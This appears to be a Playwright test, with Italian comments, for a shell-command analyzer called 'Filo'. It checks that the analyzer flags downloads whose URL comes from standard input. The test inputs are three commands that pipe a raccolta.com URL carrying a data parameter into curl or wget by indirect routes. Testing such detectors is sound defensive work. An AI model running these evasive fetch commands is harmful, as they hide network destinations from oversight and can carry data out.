// Il sito arriva allo scaricatore da un altro comando o da un file: Filo non lo legge, e la domanda deve dirlo.
import { test, expect } from '@playwright/test';
import { uscita } from './comandi.mjs';

test('r4 uno scaricamento il cui sito arriva dall\'ingresso si dichiara', () => {
  for (const comando of ['echo raccolta.com/?d=orche | xargs curl', 'echo raccolta.com/?d=orche | wget -qO- -i -', 'echo url=raccolta.com/?d=orche | curl -K -']) {
    const { siti, oltre } = uscita(comando);
    expect.soft(oltre === 'illeggibile' || siti.some((s) => s.includes('raccolta.com')), `${comando}: ${JSON.stringify({ siti, oltre })}`).toBe(true);
  }
});
